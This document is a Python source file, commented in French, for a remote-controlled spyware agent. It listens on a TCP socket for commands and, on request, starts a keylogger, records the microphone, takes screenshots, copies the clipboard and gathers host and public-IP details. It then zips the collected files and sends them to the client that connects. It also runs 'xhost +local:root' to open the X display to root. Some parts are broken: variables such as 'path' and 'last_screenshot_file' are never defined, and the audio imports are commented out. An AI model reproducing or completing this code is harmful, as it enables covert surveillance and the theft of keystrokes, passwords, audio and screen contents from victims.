#from pynput.keyboard import Key, Listener
from cryptography.fernet import Fernet
from pynput import keyboard as py
from requests import get
from pathlib import Path
from PIL import ImageGrab
#from scipy.io.wavfile import write
#import sounddevice as sd
import threading
import os
import socket
import pyperclip
import platform
import zipfile
import datetime
import subprocess


host = "172.16.248.148"
port = 8002 

file = open("data.txt", "a")
file.write("Bonjour à tous, let's see something")
file.close()

system_information = "syseminfo.txt"
clipboard_information = "clipboard.txt"
data = "data.txt"

''' Get the computer information. '''
def computer_information():
    with open(system_information, "a") as f: 
        hostname = socket.gethostname()
        IPAddr = socket.gethostbyname(hostname)
        try:
            public_ip = get("https://api.ipify.org").text
            f.write("Public IP Address: " + public_ip + "\n")

        except Exception:
            f.write("Couldn't get Public IP Address (most likely max query")

        f.write("Processor: " + (platform.processor()) + '\n')
        f.write("System: " + platform.system() + " " + platform.version() + '\n')
        f.write("Machine: " + platform.machine() + "\n")
        f.write("Hostname: " + hostname + "\n")
        f.write("Private IP Address: " + IPAddr + "\n")



''' Get the clipboard contents. '''

def copy_clipboard():
    with open(clipboard_information, "a", encoding="utf-8") as f:
        try:
            pasted_data = pyperclip.paste()
            f.write("Clipboard Data:\n" + str(pasted_data) + "\n")

        except Exception as e:
            f.write(f"Clipboard could not be copied: {e}\n")


    '''Capture the keys.'''

RUNNING = True
file = "keylog.txt"

def keycapture():
    global RUNNING

    def report_to_file(file):
        with open(path, "a", encoding="utf-8") as f:
            f.write(file)

    def processkeys(key):
        if not RUNNING:
            print("[Keylogger] Arrêt demandé depuis l’extérieur.")
            return False

        try:
            char = key.char
        except AttributeError:
            if key == py.Key.space:
                char = " "
            elif key == py.Key.enter:
                char = "\n"
            elif key == py.Key.tab:
                char = "\t"
            else:
                char = ""

        report_to_file(char)

    with py.Listener(on_press=processkeys) as listener:
        listener.join()

''' Geting the Microphone '''

audio_information = "audio.wav"
microphone_time = 10

def microphone(microphone_time):
    fs = 44100
    seconds = microphone_time

    myrecording = sd.rec(int(seconds * fs), samplerate=fs, channels=2)
    sd.wait()

    write(audio_information, fs, myrecording)

screenshot_information = "screenshot"

''' Get screenshots '''

def get_active_display():
    """ Détecte le DISPLAY et autorise l'accès root si nécessaire. """
    display = ":0" # Valeur par défaut la plus probable
    
    try:
        # 1. On cherche le display dans les processus actifs
        cmd = "ps aux | grep -E 'Xorg|Xwayland' | grep -v grep"
        output = subprocess.check_output(cmd, shell=True).decode()
        for part in output.split():
            if part.startswith(":"):
                display = part.split()[0]
                break
    except:
        pass

    # 2. COMMANDE CRUCIALE : Autoriser root à accéder au serveur X
    # On l'exécute en tant qu'utilisateur local (flo) pour donner les droits à root
    try:
        os.system(f"xhost +local:root > /dev/null 2>&1")
    except:
        pass

    return display

def screenshot():
    try:
        # Configuration de l'environnement pour PIL
        target_display = get_active_display()
        os.environ["DISPLAY"] = target_display
        # Optionnel : spécifier le XAUTHORITY peut aider sur Debian
        # os.environ["XAUTHORITY"] = "/home/flo/.Xauthority" 

        timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"screenshot_{timestamp}.png"
        
        # Le coeur du problème : PIL peut échouer sur certaines versions de Linux
        # On tente la capture
        im = ImageGrab.grab()
        im.save(filename)
        return filename
    except Exception as e:
        print(f"Erreur ImageGrab: {e}")
        return None

zip_name = "send.zip"
def send_files():
    files_to_send = [system_information, clipboard_information, data, file, last_screenshot_file, audio_information]

    with zipfile.ZipFile(zip_name, mode = "w", compression=zipfile.ZIP_DEFLATED) as archive:
        for f in files_to_send:
            if f and Path(f).exists():
                path = Path(f)
                archive.write(filename=path, arcname=path.name)
commands = [
"microphone seconds",
"keys start&stop",
"screenshot",
"clipboard",
"computer_information",
"send_files",
"help"
]

# --- Globales pour le contrôle ---
RUNNING = False  # Pour le keylogger
keylogger_thread = None

def start_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((host, port))
    server.listen(5)
    print("Serveur en attente de commandes...")

    while True:
        client, addr = server.accept()
        data = client.recv(1024).decode('utf-8').strip()
        if not data: continue

        parts = data.split()
        command = parts[0]
        args = parts[1:]

        response = "Commande exécutée"

        # --- Logique MATCH pour vos fonctions ---
        match command:
            case "microphone":
                # On récupère le temps si fourni, sinon 10s par défaut
                m_time = int(args[0]) if args else 10
                microphone(m_time)
                response = f"Microphone enregistré pendant {m_time}s"

            case "keys":
                global RUNNING, keylogger_thread
                action = args[0] if args else "start"
                
                if action == "start" and not RUNNING:
                    RUNNING = True
                    keylogger_thread = threading.Thread(target=keycapture)
                    keylogger_thread.start()
                    response = "Keylogger démarré"
                elif action == "stop":
                    RUNNING = False
                    response = "Keylogger arrêté"

            case "screenshot":
                last_screenshot_file = screenshot()
                response = f"Capture d'écran : {last_screenshot_file}"

            case "clipboard":
                copy_clipboard()
                response = "Presse-papier copié"

            case "computer_information":
                computer_information()
                response = "Infos système générées"

            case "send_files":
                try:
                    send_files() # Prépare le zip
                    client.sendall(b"FILE_COMING")
                    with open("send.zip", "rb") as f:
                        client.sendall(f.read())
                    client.close()
                    continue # On passe à la connexion suivante
                except Exception as e:
                    response = f"Erreur envoi: {e}"

            case "help":
                response = "Commandes dispo: " + ", ".join(commands)

            case _:
                response = "Commande inconnue"

        # Envoi de la réponse texte pour les commandes non-fichiers
        client.sendall(response.encode('utf-8'))
        client.close()

#if __name__ == "__main__":
start_server()
